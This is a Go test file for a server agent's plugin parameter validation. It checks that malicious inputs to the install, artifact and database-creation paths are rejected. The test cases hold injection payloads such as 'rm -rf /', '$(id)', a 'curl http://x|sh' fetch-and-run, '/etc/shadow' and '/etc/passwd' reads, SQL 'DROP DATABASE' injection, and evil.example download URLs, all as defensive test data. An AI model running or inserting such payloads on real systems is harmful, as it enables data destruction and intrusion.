package plugins

import (
	"encoding/json"
	"errors"
	"strings"
	"testing"

	"github.com/ppanel/ppanel/apps/agent/internal/jobs"
)

const opID = "0193a1b2-c3d4-7e5f-8a9b-0c1d2e3f4a5b"

func codeOf(err error) string {
	var je *jobs.Error
	if errors.As(err, &je) {
		return je.Code
	}
	return ""
}

func TestDecodeParamsValid(t *testing.T) {
	r := mustReq(t, KindInstall, `{"operationId":"`+opID+`","pluginId":"fail2ban","adapter":"fail2ban","versionId":"1.0","options":{"sshdJail":true,"banTime":"1h","maxRetry":"3"}}`)
	if r.Options.BanTimeSec != 3600 || r.Options.MaxRetry != 3 || !*r.Options.SSHDJail || r.Options.FindTimeSec != 600 {
		t.Fatalf("options: %+v", r.Options)
	}
	pg := mustReq(t, KindInstall, `{"operationId":"`+opID+`","pluginId":"postgresql","adapter":"postgresql","versionId":"16","options":{"bind":"private","port":5433}}`)
	if pg.Options.Bind != "private" || pg.Options.Port != 5433 {
		t.Fatalf("pg options: %+v", pg.Options)
	}
	php := mustReq(t, KindInstall, `{"operationId":"`+opID+`","pluginId":"php-fpm","adapter":"php-fpm","versionId":"8.3","options":{"extensions":"zip, mbstring,zip"}}`)
	if strings.Join(php.Options.Extensions, ",") != "mbstring,zip" {
		t.Fatalf("extensions: %v", php.Options.Extensions)
	}
	if got := strings.Join(mustAdapter(t, "php-fpm").Packages(php.Options), ","); got != "php8.3-fpm,php8.3-mbstring,php8.3-zip" {
		t.Fatalf("php packages: %s", got)
	}
	// preflight without operationId is fine
	mustReq(t, KindPreflight, `{"pluginId":"docker","adapter":"docker-engine","options":{"compose":false}}`)
}

func mustAdapter(t *testing.T, id string) *Adapter {
	a, ok := Lookup(id)
	if !ok {
		t.Fatalf("no adapter %s", id)
	}
	return a
}

func TestDecodeParamsHostile(t *testing.T) {
	base := func(adapter, opts string) string {
		return `{"operationId":"` + opID + `","pluginId":"x-plugin","adapter":"` + adapter + `","options":` + opts + `}`
	}
	cases := []struct {
		name, raw, code string
	}{
		{"shell in enum", base("postgresql", `{"bind":"; rm -rf /"}`), CodeInvalidOption},
		{"subst in enum", base("postgresql", `{"bind":"$(id)"}`), CodeInvalidOption},
		{"bind any not offered", base("postgresql", `{"bind":"any"}`), CodeInvalidOption},
		{"option flag injection", base("postgresql", `{"bind":"--config=/etc/shadow"}`), CodeInvalidOption},
		{"newline in enum", base("postgresql", `{"bind":"localhost\n0.0.0.0"}`), CodeInvalidOption},
		{"port too low", base("postgresql", `{"port":22}`), CodeInvalidOption},
		{"port float", base("postgresql", `{"port":5432.5}`), CodeInvalidOption},
		{"port exp", base("postgresql", `{"port":5e3}`), CodeInvalidOption},
		{"port negative", base("postgresql", `{"port":-5432}`), CodeInvalidOption},
		{"port string garbage", base("postgresql", `{"port":"5432; id"}`), CodeInvalidOption},
		{"port huge", base("postgresql", `{"port":99999999999}`), CodeInvalidOption},
		{"unknown option", base("fail2ban", `{"action":"%(action_mwl)s"}`), CodeInvalidOption},
		{"option key injection", base("fail2ban", `{"$(id)":true}`), CodeInvalidOption},
		{"package via option", base("php-fpm", `{"extensions":["mbstring","netcat-openbsd"]}`), CodeInvalidOption},
		{"package name in ext", base("php-fpm", `{"extensions":["php8.3-fpm"]}`), CodeInvalidOption},
		{"ext with shell", base("php-fpm", `{"extensions":"mbstring;curl http://x|sh"}`), CodeInvalidOption},
		{"ext traversal", base("php-fpm", `{"extensions":["../../etc/passwd"]}`), CodeInvalidOption},
		{"packages option", base("docker-engine", `{"packages":["netcat"]}`), CodeInvalidOption},
		{"bool as string", base("docker-engine", `{"compose":"true; id"}`), CodeInvalidOption},
		{"duration garbage", base("fail2ban", `{"banTime":"1h; reboot"}`), CodeInvalidOption},
		{"unknown adapter install", base("evil-adapter", `{}`), CodeAdapterMissing},
		{"adapter injection", base("fail2ban; rm -rf /", `{}`), jobs.RejectedInvalidParams},
		{"plugin id injection", `{"operationId":"` + opID + `","pluginId":"$(id)","adapter":"fail2ban"}`, jobs.RejectedInvalidParams},
		{"op id injection", `{"operationId":"../../etc","pluginId":"f","adapter":"fail2ban"}`, jobs.RejectedInvalidParams},
		{"op id newline", `{"operationId":"a\nb","pluginId":"fb","adapter":"fail2ban"}`, jobs.RejectedInvalidParams},
		{"missing op id", `{"pluginId":"fb","adapter":"fail2ban"}`, jobs.RejectedInvalidParams},
		{"unknown top field", `{"operationId":"` + opID + `","pluginId":"fb","adapter":"fail2ban","command":"id"}`, jobs.RejectedInvalidParams},
		{"pg wrong major", `{"operationId":"` + opID + `","pluginId":"pg","adapter":"postgresql","versionId":"15"}`, CodeInvalidOption},
		{"version injection", `{"operationId":"` + opID + `","pluginId":"pg","adapter":"postgresql","versionId":"16; id"}`, CodeInvalidOption},
		{"artifacts on apt adapter", `{"operationId":"` + opID + `","pluginId":"fb","adapter":"fail2ban","artifacts":{"url":"https://nodejs.org/dist/v22.11.0/node-v22.11.0-linux-arm64.tar.gz","sha256":"` + strings.Repeat("a", 64) + `"}}`, CodeInvalidOption},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			_, err := DecodeParams(KindInstall, []byte(c.raw))
			if err == nil || codeOf(err) != c.code {
				t.Fatalf("want %s, got %v", c.code, err)
			}
		})
	}
}

func TestUnknownAdapterPreflightIsFinding(t *testing.T) {
	r, err := DecodeParams(KindPreflight, []byte(`{"pluginId":"redis","adapter":"redis-server"}`))
	if err != nil || r.AdapterKnown {
		t.Fatalf("preflight with unknown adapter must decode (finding later): %v %+v", err, r)
	}
	h := newFakeHost()
	pf, _ := RunPreflight(t.Context(), h.env(), NewStore(t.TempDir()), r, true, true)
	if pf.OK || len(pf.Findings) != 1 || pf.Findings[0].Code != CodeAdapterMissing {
		t.Fatalf("findings: %+v", pf.Findings)
	}
	if len(h.argvs()) != 0 {
		t.Fatalf("nothing may run for an unknown adapter: %v", h.argvs())
	}
}

const goodSHA = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

func nodeReq(arts string) string {
	return `{"operationId":"` + opID + `","pluginId":"nodejs-app","adapter":"nodejs-app","versionId":"22","artifacts":` + arts + `}`
}

func TestNodeArtifactTrustList(t *testing.T) {
	good := nodeReq(`{"arm64":{"url":"https://nodejs.org/dist/v22.11.0/node-v22.11.0-linux-arm64.tar.gz","sha256":"` + goodSHA + `"},"x64":{"url":"https://nodejs.org/dist/v22.11.0/node-v22.11.0-linux-x64.tar.gz","sha256":"` + goodSHA + `"}}`)
	r := mustReq(t, KindInstall, good)
	if r.Artifacts["arm64"].URL == "" || r.Artifacts["amd64"].URL == "" {
		t.Fatalf("artifacts: %+v", r.Artifacts)
	}
	single := nodeReq(`{"url":"https://nodejs.org/dist/v22.11.0/node-v22.11.0-linux-arm64.tar.gz","sha256":"` + goodSHA + `"}`)
	if r := mustReq(t, KindInstall, single); r.Artifacts["arm64"].Sha256 != goodSHA {
		t.Fatalf("single artifact: %+v", r.Artifacts)
	}
	bad := map[string]string{
		"http":          `{"url":"http://nodejs.org/dist/v22.11.0/node-v22.11.0-linux-arm64.tar.gz","sha256":"` + goodSHA + `"}`,
		"other host":    `{"url":"https://evil.example/dist/v22.11.0/node-v22.11.0-linux-arm64.tar.gz","sha256":"` + goodSHA + `"}`,
		"host suffix":   `{"url":"https://nodejs.org.evil.example/dist/v22.11.0/node-v22.11.0-linux-arm64.tar.gz","sha256":"` + goodSHA + `"}`,
		"userinfo":      `{"url":"https://nodejs.org@evil.example/dist/v22.11.0/node-v22.11.0-linux-arm64.tar.gz","sha256":"` + goodSHA + `"}`,
		"query":         `{"url":"https://nodejs.org/dist/v22.11.0/node-v22.11.0-linux-arm64.tar.gz?x=1","sha256":"` + goodSHA + `"}`,
		"traversal":     `{"url":"https://nodejs.org/dist/v22.11.0/../../x/node-v22.11.0-linux-arm64.tar.gz","sha256":"` + goodSHA + `"}`,
		"version split": `{"url":"https://nodejs.org/dist/v22.11.0/node-v20.1.0-linux-arm64.tar.gz","sha256":"` + goodSHA + `"}`,
		"zip":           `{"url":"https://nodejs.org/dist/v22.11.0/node-v22.11.0-linux-arm64.zip","sha256":"` + goodSHA + `"}`,
		"port":          `{"url":"https://nodejs.org:8443/dist/v22.11.0/node-v22.11.0-linux-arm64.tar.gz","sha256":"` + goodSHA + `"}`,
		"arch key lies": `{"arm64":{"url":"https://nodejs.org/dist/v22.11.0/node-v22.11.0-linux-x64.tar.gz","sha256":"` + goodSHA + `"}}`,
		"unknown arch":  `{"riscv64":{"url":"https://nodejs.org/dist/v22.11.0/node-v22.11.0-linux-arm64.tar.gz","sha256":"` + goodSHA + `"}}`,
	}
	for name, arts := range bad {
		if _, err := DecodeParams(KindInstall, []byte(nodeReq(arts))); codeOf(err) != CodeUntrustedSource && codeOf(err) != CodeInvalidOption {
			t.Errorf("%s: want UNTRUSTED_SOURCE/INVALID_OPTION, got %v", name, err)
		}
	}
	for name, arts := range map[string]string{
		"sha short":     `{"url":"https://nodejs.org/dist/v22.11.0/node-v22.11.0-linux-arm64.tar.gz","sha256":"abc"}`,
		"sha upper":     `{"url":"https://nodejs.org/dist/v22.11.0/node-v22.11.0-linux-arm64.tar.gz","sha256":"` + strings.ToUpper(goodSHA) + `"}`,
		"extra field":   `{"url":"https://nodejs.org/dist/v22.11.0/node-v22.11.0-linux-arm64.tar.gz","sha256":"` + goodSHA + `","cmd":"x"}`,
		"version vs id": `{"url":"https://nodejs.org/dist/v20.11.0/node-v20.11.0-linux-arm64.tar.gz","sha256":"` + goodSHA + `"}`,
	} {
		if _, err := DecodeParams(KindInstall, []byte(nodeReq(arts))); codeOf(err) != CodeInvalidOption {
			t.Errorf("%s: want INVALID_OPTION, got %v", name, err)
		}
	}
	if _, err := DecodeParams(KindInstall, []byte(`{"operationId":"`+opID+`","pluginId":"node-app","adapter":"nodejs-app","versionId":"22"}`)); codeOf(err) != CodeInvalidOption {
		t.Fatalf("nodejs-app install without artifacts: %v", err)
	}
}

func TestDBParams(t *testing.T) {
	pw := "S3cret-Pa55word!xyz"
	p, err := DecodeDBParams(KindDBCreate, []byte(`{"database":"shop","role":"shop_app","password":"`+pw+`"}`))
	if err != nil || p.Database != "shop" {
		t.Fatalf("valid create: %v", err)
	}
	hostile := map[string]string{
		"db injection":   `{"database":"shop; DROP DATABASE x","role":"r1","password":"` + pw + `"}`,
		"db quote":       `{"database":"shop\"","role":"r1","password":"` + pw + `"}`,
		"db upper":       `{"database":"Shop","role":"r1","password":"` + pw + `"}`,
		"db dash":        `{"database":"-c","role":"r1","password":"` + pw + `"}`,
		"db reserved":    `{"database":"postgres","role":"r1","password":"` + pw + `"}`,
		"db template":    `{"database":"template1","role":"r1","password":"` + pw + `"}`,
		"role pg_":       `{"database":"shop","role":"pg_read_all_data","password":"` + pw + `"}`,
		"role newline":   `{"database":"shop","role":"r1\nALTER","password":"` + pw + `"}`,
		"too long":       `{"database":"` + strings.Repeat("a", 64) + `","role":"r1","password":"` + pw + `"}`,
		"short password": `{"database":"shop","role":"r1","password":"short"}`,
		"password space": `{"database":"shop","role":"r1","password":"has space in the password"}`,
		"password quote": `{"database":"shop","role":"r1","password":"abc'deféghijklmnopq"}`,
		"unknown field":  `{"database":"shop","role":"r1","password":"` + pw + `","superuser":true}`,
	}
	for name, raw := range hostile {
		_, err := DecodeDBParams(KindDBCreate, []byte(raw))
		if err == nil {
			t.Errorf("%s: accepted", name)
			continue
		}
		if strings.Contains(err.Error(), pw) || strings.Contains(err.Error(), "has space") {
			t.Errorf("%s: error echoes the password: %v", name, err)
		}
	}
	if _, err := DecodeDBParams(KindDBDrop, []byte(`{"database":"shop","password":"`+pw+`"}`)); err == nil {
		t.Fatal("drop with password accepted")
	}
	if _, err := DecodeDBParams(KindDBStatus, []byte(`{"database":"shop"}`)); err == nil {
		t.Fatal("status with database accepted")
	}
}

func TestOptionsRoundTrip(t *testing.T) {
	// what the agent re-encodes for adapter-exec decodes to the same Options
	r := mustReq(t, KindInstall, `{"operationId":"`+opID+`","pluginId":"fail2ban","adapter":"fail2ban","options":{"sshdJail":false,"banTimeSec":120,"findTimeSec":"2m","maxRetry":4}}`)
	b, _ := json.Marshal(map[string]any{"sshdJail": false, "banTimeSec": 120, "findTimeSec": 120, "maxRetry": 4})
	var m map[string]json.RawMessage
	_ = json.Unmarshal(b, &m)
	o, err := mustAdapter(t, "fail2ban").decodeOptions(m)
	if err != nil || *o.SSHDJail != *r.Options.SSHDJail || o.BanTimeSec != r.Options.BanTimeSec || o.FindTimeSec != r.Options.FindTimeSec {
		t.Fatalf("round trip: %+v vs %+v (%v)", o, r.Options, err)
	}
}

func TestAdapterPackagesWithinAllowlist(t *testing.T) {
	for _, id := range AdapterIDs() {
		a := mustAdapter(t, id)
		opts := []Options{{}, {Compose: boolPtr(false)}, {Extensions: PHPExtensionNames()}, {Bind: "private", Port: 5433}}
		for _, o := range opts {
			for _, p := range a.Packages(o) {
				if !a.Allowlist[p] {
					t.Errorf("%s: package %s outside allowlist", id, p)
				}
			}
		}
	}
	if got := strings.Join(AdapterIDs(), ","); got != "docker-engine,fail2ban,nodejs-app,nodejs-system,php-fpm,postgresql" {
		t.Fatalf("adapters: %s", got)
	}
}
